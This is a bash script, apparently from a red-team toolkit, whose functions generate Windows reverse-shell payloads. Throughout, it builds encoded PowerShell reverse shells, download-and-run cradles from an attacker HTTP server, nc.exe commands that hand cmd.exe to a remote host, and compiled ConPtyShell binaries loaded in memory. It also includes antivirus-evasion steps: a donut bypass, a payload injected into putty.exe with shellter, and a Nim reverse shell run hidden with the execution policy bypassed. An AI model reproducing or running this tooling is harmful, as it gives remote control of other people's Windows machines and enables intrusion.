#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

prepare_generic_windows_shell() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    if [ -z "$http_ip" ]; then
        echo "HTTP IP address must be set before creating shell."
        return 1
    fi
    if [ -z "$http_port" ]; then
        echo "HTTP port must be set before creating shell."
        return 1
    fi
}

get_powershell_reverse_shell() {    
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_shell.ps1 | sed -E 's/^\$host_port=.*/\$host_port='$host_port';/g' | sed -E 's/^\$host_ip=.*/\$host_ip="'$host_ip'";/g' )
    reverse_shell=$(echo "$reverse_shell" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g')
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")
}

get_powershell_reverse_shell_cmd() {    
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_shell_cmd.ps1 | sed -E 's/^\$host_port=.*/\$host_port='$host_port';/g' | sed -E 's/^\$host_ip=.*/\$host_ip="'$host_ip'";/g' )
    reverse_shell=$(echo "$reverse_shell" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/ =/=/g' | sed -E 's/= /=/g' | sed -E 's/; /;/g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/ \{/\{/g' | sed -E 's/\{ /\{/g' | sed -E 's/ \}/\}/g' | sed -E 's/\} /\}/g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/if /if/g' | sed -E 's/while /while/g' | sed -E 's/try /try/g')
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")
}

get_nc_exe_reverse_shell() {
    cp /usr/share/windows-resources/binaries/nc.exe .
    local reverse_shell="nc.exe ${host_ip} ${host_port} -e cmd.exe"
    if [[ ! -z $reverse_type ]] && [[ $reverse_type == "minimal" ]]; then
        echo "$reverse_shell"
        return 0
    
    else 
        set_windows_temp_dir
        echo "cd $temp_dir;"
        generate_windows_download "nc.exe" "$temp_dir\\nc.exe"
        echo "$temp_dir\\$reverse_shell"    
    fi
}

get_powercat_reverse_shell() {
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    cp /usr/share/windows-resources/powercat/powercat.ps1 .
    local target_psfile="reverse_shell_powercat_${host_ip}_${host_port}.ps1"
    cp $SCRIPTDIR/../ps1/reverse_shell_powercat.ps1 $target_psfile
    sed -E -i 's/\$\{http_ip\}/'$http_ip'/g' $target_psfile 
    sed -E -i 's/\$\{http_port\}/'$http_port'/g' $target_psfile
    sed -E -i 's/\$\{host_port\}/'$host_port'/g' $target_psfile
    sed -E -i 's/\$\{host_ip\}/'$host_ip'/g' $target_psfile
    output_cmd=$(generate_iwr_cradle "$target_psfile")
    echo "$output_cmd"
}


get_powershell_interactive_shell() {

    prepare_generic_windows_shell
    local shell_file_name="reverse_interactive_shell_${host_ip}_${host_port}.ps1"
    cp $SCRIPTDIR/../ps1/reverse_interactive_shell.ps1 $shell_file_name
    sed -i -E 's/\{host_port\}/"'$host_port'";/g' $shell_file_name
    sed -i -E 's/\{host_ip\}/"'$host_ip'";/g' $shell_file_name
    local stty_size=$(stty size)
    local stty_rows=$(echo "$stty_size" | awk '{print $1}')
    local stty_cols=$(echo "$stty_size" | awk '{print $2}')
    sed -i -E 's/\{stty_rows\}/"'$stty_rows'";/g' $shell_file_name
    sed -i -E 's/\{stty_cols\}/"'$stty_cols'";/g' $shell_file_name    
    if [[ -z $reverse_shell_option ]] || [[ $reverse_shell_option == *"cradle"* ]]; then
        reverse_shell=$(generate_iwr_cradle "$shell_file_name")
    elif [[ $reverse_shell_option == *"download"* ]]; then
        reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_interactive_shell_stub.ps1 | sed -E 's/\$\{http_ip\}/'$http_ip'/g' | sed -E 's/\$\{http_port\}/'$http_port'/g' | sed -E 's/\$\{filename\}/'$shell_file_name'/g')
    fi
    if [[ ! -z "$powershell_additional_commands" ]]; then
        reverse_shell=$(echo "$reverse_shell" | sed -E 's/\$\{additional_commands\}/'$powershell_additional_commands'/g')
    fi
    if [[ ! -z $background_shell ]] && [[ "$background_shell" == "false" ]]; then
        reverse_shell=$(echo "$reverse_shell" | sed -E '/Start-Process/d')
    else
        reverse_shell=$(echo "$reverse_shell" | sed -E '/\. \.\\/d')
    fi
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")

}

prepare_conpty() {
    local target_file=$1
    if [[ -z $target_file ]]; then
        echo "Target file must be specified for prepare_conpty."
        return 1
    fi
    stty_size=$(stty size)
    stty_rows=$(echo "$stty_size" | awk '{print $1}')
    stty_cols=$(echo "$stty_size" | awk '{print $2}')
    sed -E -i 's/\{host_ip\}/'"$host_ip"'/g' $target_file
    sed -E -i 's/\{host_port\}/'"$host_port"'/g' $target_file
    sed -E -i 's/\{stty_rows\}/'"$stty_rows"'/g' $target_file
    sed -E -i 's/\{stty_cols\}/'"$stty_cols"'/g' $target_file
}

# special, do not do cmd=$(get_powershell_interactive_shell)
# because this function outputs too much unnecessary text
# use the cmd that is set after running this function instead
get_powershell_interactive_shell_compiled() {
    prepare_generic_windows_shell
    cp -rf $SCRIPTDIR/../cs/ConPtyShell .

    if [[ -z $dotnet_command ]]; then
        dotnet_command="csc"
    fi
    prepare_conpty "ConPtyShell/ConPtyShell.cs"
    build_dotnet "ConPtyShell"
    if [[ ! -f ConPtyShell.done ]]; then
        unzip -qq -o build.zip 
        cp build/$output_file .
    fi
    if [[ -z $target_folder ]]; then
        target_folder="c:\\windows\\temp\\"
    fi
    cmd=$(generate_windows_download "$output_file" "$target_folder$output_file")
    stty_size=$(stty size)
    cmd+="$target_folder$output_file $host_ip $host_port $stty_rows $stty_cols;"
    cmd=$(encode_powershell "$cmd")
}

get_powershell_interactive_shell_reflected() {
    dotnet_command="build"
    get_powershell_interactive_shell_compiled
    if [ -z $output_file ]; then
        echo "Output file not found after compilation."
        return 1
    fi
    cp $SCRIPTDIR/../ps1/PrepareReflect.ps1 . 
    sed -i -E 's/\{TARGET_FILE\}/ConPtyShell\\build\\'$output_file'/g' PrepareReflect.ps1
    sed -i -E 's/\{OUTPUT_FILE\}/ConPtyShell.txt/g' PrepareReflect.ps1
    scp PrepareReflect.ps1 $windows_username@$windows_computername:~/PrepareReflect.ps1 >> $trail_log
    ssh $windows_username@$windows_computername "powershell -ExecutionPolicy Bypass ./PrepareReflect.ps1" 
    scp $windows_username@$windows_computername:~/ConPtyShell.txt . >> $trail_log
    #echo "\$payload = \"$(cat ConPtyShell.txt | tr -d '\r\n')\"" > payload_base64.txt
    payload_base64_txt="ConPtyShell.txt"
    cp $SCRIPTDIR/../ps1/Reflect.ps1 .
    sed -i -E 's/\{http_ip\}/'"$http_ip"'/g' Reflect.ps1
    sed -i -E 's/\{http_port\}/'"$http_port"'/g' Reflect.ps1
    sed -i -E "s/\{PAYLOAD_BASE64_TXT\}/$payload_base64_txt/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_BIN\}/$output_file/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_CLASS\}/ConPtyShellMainClass/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_METHOD\}/ConPtyShellMain/g" Reflect.ps1
    cmd=$(generate_windows_download "Reflect.ps1" "C:\\windows\\temp\\Reflect.ps1")
    cmd+="cd C:\\windows\\temp;"
    cmd+=". .\\Reflect.ps1;"
    cmd+="Invoke-Reflect $host_ip $host_port $stty_rows $stty_cols;"

}

set_powershell_interactive_shell_memory() {
    get_powershell_interactive_shell_memory
}


build_conpty_generic() {
    local dotnet_command="build"
    prepare_generic_windows_shell
    local target_conpty_dir="ConPtyShell_${host_ip}_${host_port}"    
    if [[ -d $target_conpty_dir ]]; then
        rm -rf $target_conpty_dir
    fi
    if [[ -z $conty_commands ]]; then
        echo "ConPty commands not set."
    fi
    local contry_extension=dll
    cp -rf $SCRIPTDIR/../cs/ConPtyShell $target_conpty_dir
    prepare_conpty "$target_conpty_dir/ConPtyShell.cs"
    if [[ ! -f $target_conpty_dir/$target_conpty_dir.csproj ]]; then
        echo "$target_conpty_dir.csproj not found in $target_conpty_dir. Copying original over to $target_conpty_dir.csproj"
        mv $target_conpty_dir/ConPtyShell.csproj $target_conpty_dir/$target_conpty_dir.csproj
    fi
    if [[ ! -z $conty_commands ]] && [[ $conty_commands == *"dll"* ]]; then
        sed -i -E 's/Exe/Library/g' $target_conpty_dir/$target_conpty_dir.csproj
        contry_extension=dll
    elif [[ ! -z $conty_commands ]] && [[ $conty_commands == *"exe"* ]]; then
        sed -i -E 's/Library/Exe/g' $target_conpty_dir/$target_conpty_dir.csproj
        contry_extension=exe
    fi
    if [[ -z $dotnet_command ]]; then
        dotnet_command="build"
    fi
    build_dotnet "$target_conpty_dir"
    if [[ ! -f $target_conpty_dir.done ]]; then
        echo "Compilation failed. Please check the build logs."
        return 1
    fi
    unzip -qq -o $target_build_dir.zip
    dll_name="$target_build_dir/$target_conpty_dir.$contry_extension"
    payload_output="$dll_name"
    payload_file="$dll_name"
    local dll_basename=$(basename "$dll_name")
    generate_windows_download "$dll_name" "$dll_basename"
}

build_conpty_dll() {
    local conty_commands="dll"
    build_conpty_generic
    binary_name=$(basename $payload_output)

}
build_conpty_exe() {
    local conty_commands="exe"
    build_conpty_generic
    binary_name=$(basename $payload_output)
}

create_powershell_interactive_shell_memory() {
    get_powershell_interactive_shell_memory
}

get_powershell_interactive_shell_memory() {

    build_conpty_dll
    create_reverse_shell_with_target_dll "$target_build_dir/$output_file" "ConPtyShellMainClass" "ConPtyShellMain"

}

get_powershell_interactive_shell_injection() {
    build_conpty_exe
    local target_binary="$target_build_dir/$output_file"
    create_donut_bypass
    cmd="$output_cmd"
}

create_reverse_shell_with_target_dll() {
    local target_dll=$1
    if [[ -z $target_dll ]]; then
        echo "Target DLL must be specified."
        return 1
    fi
    local payload_class=$2
    if [[ -z $payload_class ]]; then
        echo "Payload class must be specified."
        return 1
    fi
    local payload_method=$3
    if [[ -z $payload_method ]]; then
        echo "Payload method must be specified."
        return 1
    fi
    local payload_file=${target_dll%.dll}.txt
    echo "$payload_file, $payload_class, $payload_method"
    gzip -c "$target_dll" | base64 -w0 > "$payload_file"
    payload_file=$(escape_sed "$payload_file")
    local target_psfile="reverse_shell_in_memory_${host_ip}_${host_port}.ps1"
    cp $SCRIPTDIR/../ps1/reverse_shell_in_memory.ps1 $target_psfile
    sed -i -E 's/\{http_ip\}/'"$http_ip"'/g' $target_psfile
    sed -i -E 's/\{http_port\}/'"$http_port"'/g' $target_psfile
    sed -i -E "s/\{payload_file\}/$payload_file/g" $target_psfile
    sed -i -E "s/\{payload_class\}/$payload_class/g" $target_psfile
    sed -i -E "s/\{payload_method\}/$payload_method/g" $target_psfile
    if [[ -z "$reverse_shell_option" ]] || [[ $reverse_shell_option == *"cradle"* ]]; then
       output_cmd=$(generate_iwr_cradle "$target_psfile")
    else
        output_cmd=$(cat $target_psfile)
        output_cmd=$(minimize_script "$output_cmd")
        output_cmd=$(encode_powershell "$output_cmd")
    fi
    echo "$output_cmd"
    cmd="$output_cmd"
}

get_windows_binaries_powershell() {
    local windows_binary="$1"
    if [ -z "$windows_binary" ]; then
        echo "Windows binary must be specified."
        return 1
    fi
    windows_binary_fullpath="/usr/share/windows-resources/binaries/$windows_binary"
    if [ -f "$windows_binary_fullpath" ]; then
        cp "$windows_binary_fullpath" .
    fi
    if [ -f "$windows_binary" ]; then
        if [ -z "$http_ip" ]; then
            echo "HTTP IP address must be set before running interactive shell."
            return 1
        fi
        if [ -z "$http_port" ]; then
            echo "HTTP port must be set before running interactive shell."
            return 1
        fi        
        download="iwr -Uri http://$http_ip:$http_port/plink.exe -OutFile"' C:\windows\temp\plink.exe;'
        if [ "$encode_shell" == "false" ]; then
            echo "$download"
            return 0
        fi
        echo $(encode_powershell "$download")
      fi
}


get_nc_reverse_shell_powershell() {
    cp /usr/share/windows-resources/binaries/nc.exe .
    if [ -f "nc.exe" ]; then
        if [ -z "$host_port" ]; then
            host_port=4444  # Default reverse shell port
        fi
        if [ -z "$host_ip" ]; then
            host_ip=$(get_host_ip)  # Function to get the host IP address
        fi
        if [ -z "$http_ip" ]; then
            echo "HTTP IP address must be set before running interactive shell."
            return 1
        fi
        if [ -z "$http_port" ]; then
            echo "HTTP port must be set before running interactive shell."
            return 1
        fi        
        reverse_shell="iwr -Uri http://$http_ip:$http_port/nc.exe -OutFile"' C:\windows\temp\nc.exe;'
        reverse_shell+='C:\windows\temp\nc.exe '"$host_ip $host_port -e cmd.exe"
        if [ "$encode_shell" == "false" ]; then
            echo "$reverse_shell"
            return 0
        fi
        echo $(encode_powershell "$reverse_shell")
     fi

}

create_shellter_payload() {
    local download_url="https://the.earth.li/~sgtatham/putty/latest/w32/putty.exe"
    if [[ -f "putty.exe" ]]; then
        echo "putty.exe already exists."
    else
        wget $download_url -O putty.exe
    fi
    if [[ -f shellter.done ]]; then
        echo "shellter.done already exists."
        return 0
    fi
    if [[ -z $cmd ]]; then
        cmd=$(get_powershell_interactive_shell)
    fi
    shellter #-p winexec --cmd \"$cmd\" --stealth
    touch shellter.done

}

create_nim_reverse_shell() {
    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    local url="https://raw.githubusercontent.com/Sn1r/Nim-Reverse-Shell/refs/heads/main/rev_shell.nim"
    #local url="https://gist.githubusercontent.com/mttaggart/d119b13b248cdc7c9df264e432e60892/raw/1bf8e5abe3aa6705ec68f3b09811a729e20bd204/nimrs.nim"
    if [[ ! -f "rev_shell.nim" ]]; then
        wget $url -O rev_shell.nim
    fi
    cp rev_shell.nim temp.nim
    sed -E -i "s/v1 = .*/v1 = \"$host_ip\"/g" temp.nim
    sed -E -i "s/v2 = .*/v2 = \"$host_port\"/g" temp.nim 
    sed -E -i "s/execProcess\(.*/execProcess\(\"powershell -ep bypass -w hidden -nop -c \" \& c\)/g" temp.nim
    #sed -E -i "s/ address = .*/ address = \"$host_ip\"/g" temp.nim
    #sed -E -i "s/ port = .*/ port = $host_port/g" temp.nim
    nim c -d:mingw --app:gui --verbosity:0 temp.nim
    if [[ -f "temp.exe" ]]; then
        random_name=$RANDOM
        cmd=$(generate_windows_download "temp.exe" "C:\\Windows\\Temp\\temp_$random_name.exe")
        cmd+="c:\\Windows\\Temp\\temp_$random_name.exe;"
        cmd=$(encode_powershell "$cmd")
        echo "$cmd"
    fi
}
